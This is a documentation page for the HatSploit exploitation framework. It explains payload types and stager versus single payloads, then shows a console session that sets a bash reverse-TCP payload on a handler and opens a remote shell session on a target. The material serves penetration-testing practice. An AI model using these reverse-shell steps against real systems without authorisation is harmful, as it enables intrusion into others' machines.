## About Payloads

HatSploit payloads intended to be sent to the target after successful module execution, if a module has the ability to send payloads. Payloads has three types - `one_side`, `reverse_tcp` and `bind_tcp`.

* `one_side` - payload intended to be sent to the target with no response.
* `reverse_tcp` - payload intended to be sent to the target with expected response in form of reverse tcp connection.
* `bind_tcp` - payload intended to be sent to the target, and the handler knows that it should connect to the executed payload.

Also, payloads have two categories - `stager` and `single`.

* `stager` (staged payload) - executable files should be sent through send methods, which means that stagers touch the disk.
* `singler` (single payload) - just one line command should be sent, which means that singles does not touch the disk.

For learning how to write HatSploit payloads: [[Writing Payloads]]

## Using Payload

For using payload with a module, you should not use the `use` command or something like this, just do `set PAYLOAD <payload|number>` if the module has a `PAYLOAD` option available (get a list of module options - `show options`).

**NOTE:** You can set the payload by its number from `search` or `show` lists.

```
(hsf)> use exploit/generic/handler/reverse_tcp
(hsf: exploit: Reverse TCP Handler)> set payload unix/generic/bash_reverse_tcp
[i] PAYLOAD ==> unix/generic/bash_reverse_tcp
(hsf: exploit: Reverse TCP Handler)> show options
 
Module Options (exploit/generic/handler/reverse_tcp):
 
    Option     Value                            Required    Description                 
    ------     -----                            --------    -----------                 
    BLINDER    no                               no          Use Blinder.                
    LHOST      0.0.0.0                          yes         Local host to listen on.    
    LPORT      8888                             yes         Local port to listen on.    
    PAYLOAD    unix/generic/bash_reverse_tcp    yes         Payload to use.             
 
 
Payload Options (unix/generic/bash_reverse_tcp):
 
    Option    Value           Required    Description                
    ------    -----           --------    -----------                
    RHOST     192.168.1.95    yes         Remote host to connect.    
    RPORT     8888            yes         Remote port to connect.    
 
(hsf: exploit: Reverse TCP Handler)>
```

As we can see, the module has a pre-configured payload in it - `unix/generic/bash_reverse_tcp`. `unix/generic/bash_reverse_tcp` - a payload that is intended to be sent to the target after getting a reverse shell connection.

As you can see, the payload has its own options, they can be set by using the `set` command (like module options).

```
Payload Options (unix/generic/bash_reverse_tcp):
 
    Option    Value           Required    Description                
    ------    -----           --------    -----------                
    RHOST     192.168.1.95    yes         Remote host to connect.    
    RPORT     8888            yes         Remote port to connect.
```

Let's run this module and wait for reverse shell connections after the connection will be accepted, the module will send our configured payload to a target.

```
(hsf: exploit: Reverse TCP Handler)> run
 
[*] Starting TCP listener on port 8888...
[*] Establishing connection (127.0.0.1:63511 -> 0.0.0.0:8888)...
[*] Sending command payload stage...
[*] Starting TCP listener on port 8888...
[*] Establishing connection (192.168.1.95:63512 -> 0.0.0.0:8888)...
[+] Shell session 0 opened at 2022-02-20 16:40:28 MSK!
[*] Interacting with session 0...
[i] Type quit to stop interaction.
 
whoami
enty8080
quit
[+] Exploit module completed!
```

As you can see, after the payload has been sent, session `0` was opened. This is an example of the `reverse_tcp` payload, it just sent a reverse TCP connection and HatSploit handled it and saved it as a session. To interact with the session again use `sessions -i 0`.

Learn about sessions - [[Sessions Management]]